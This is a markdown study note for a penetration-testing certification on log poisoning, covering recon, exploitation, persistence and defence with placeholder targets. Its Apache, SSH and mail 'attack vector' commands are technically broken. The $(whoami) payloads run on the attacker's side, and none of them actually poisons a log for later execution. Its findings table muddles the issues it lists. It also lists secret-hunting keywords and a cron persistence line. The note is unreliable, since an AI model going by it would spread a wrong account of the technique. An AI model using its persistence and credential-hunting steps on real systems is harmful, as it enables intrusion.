```markdown
---
tags:
  - cpts
  - penetration-testing
  - "log-poisoning"
date: "{{DATE}}"
status: complete
difficulty: intermediate
---

# Log Poisoning

> **🎯 Objective:** Understand and exploit log poisoning techniques to achieve Remote Code Execution (RCE).

---

## 📋 Overview

Log poisoning is a technique where an attacker manipulates the contents of logs on a target system. This can be used to inject malicious commands or data that, when processed by the system, lead to arbitrary code execution.

**Key Concepts:**
- Log Poisoning
- Remote Code Execution (RCE)
- Apache Logs
- SSH Logs
- Mail Logs
- FTP Logs

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -sC -sV {{TARGET_IP}}
```

### Service-Specific Enumeration
For Apache logs:
```bash
curl http://{{TARGET_IP}}/server-status?auto | grep 'Scoreboard'
```
For SSH logs:
```bash
ssh-keyscan -H {{TARGET_IP}} >> ~/.ssh/known_hosts
grep {{USERNAME}} /var/log/auth.log
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `access_log` / `error_log` | Apache logs containing user requests and errors |
| `/var/log/maillog` | Mail server logs with potential RCE vectors |
| `/var/log/auth.log` | SSH login attempts and authentication details |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Apache logs contain unescaped user input | Allows RCE via crafted requests | High |
| SSH log files writable by non-root users | Potential for privilege escalation | Medium |
| Mail server logs with plaintext credentials | Direct access to sensitive information | Critical |

### Misconfiguration Checklist
- [ ] Apache logs are world-writable.
- [ ] SSH logs contain unfiltered user input.
- [ ] FTP logs are accessible and contain sensitive data.

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Apache Log Poisoning
```bash
curl -X POST http://{{TARGET_IP}}/cgi-bin/logpoison.cgi?cmd=echo%20'$(whoami)>&2'
```

### Attack Vector 2: SSH Log Poisoning
```bash
ssh {{USERNAME}}@{{TARGET_IP}} "echo 'command=$(whoami)' >> /var/log/auth.log"
```

### Attack Vector 3: Mail Log Poisoning
```bash
echo "From: attacker@example.com\nTo: victim@example.com\nSubject: Test\n\n$(whoami)" | mail -s "Test" {{USERNAME}}@{{TARGET_IP}}
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
grep $(id -u) /etc/passwd
sudo -l
```

### Persistence & Lateral Movement
```bash
echo "*/5 * * * * /bin/bash -c 'whoami > /tmp/whoami.txt'" | crontab -
ssh-copy-id {{USERNAME}}@{{TARGET_IP}}
```

---

## 🗺️ Exam Mental Model

```text
Log Poisoning -> Unescaped Input -> RCE
Apache Logs -> Crafted Requests -> Command Execution
SSH Logs -> Writable by Non-Root Users -> Privilege Escalation
Mail Logs -> Plaintext Credentials -> Information Disclosure
```

> [!SUCCESS] Log Poisoning Rule of Thumb
> Always check for writable logs and unescaped user input.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Apache log poisoning | Monitor for unusual entries in access_log/error_log | Use proper escaping techniques, restrict write permissions |
| SSH log poisoning | Audit auth.log for suspicious commands | Restrict log file permissions to root only |
| Mail log poisoning | Review maillog for unauthorized emails | Implement strict email filtering and logging |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Apache logs can be poisoned with unescaped input.
> 2. SSH logs should not be writable by non-root users.
> 3. Mail server logs may contain plaintext credentials.

---

## 🔗 Related Topics

- [[log-injection]]
- [[web-application-security]]
- [[ssh-hardening]]

---

## 🧪 Practice

- [ ] HTB Room: LogPoison
- [ ] CTF Challenge: ApacheLogRCE
- [ ] Reproduce exploit manually without tools
```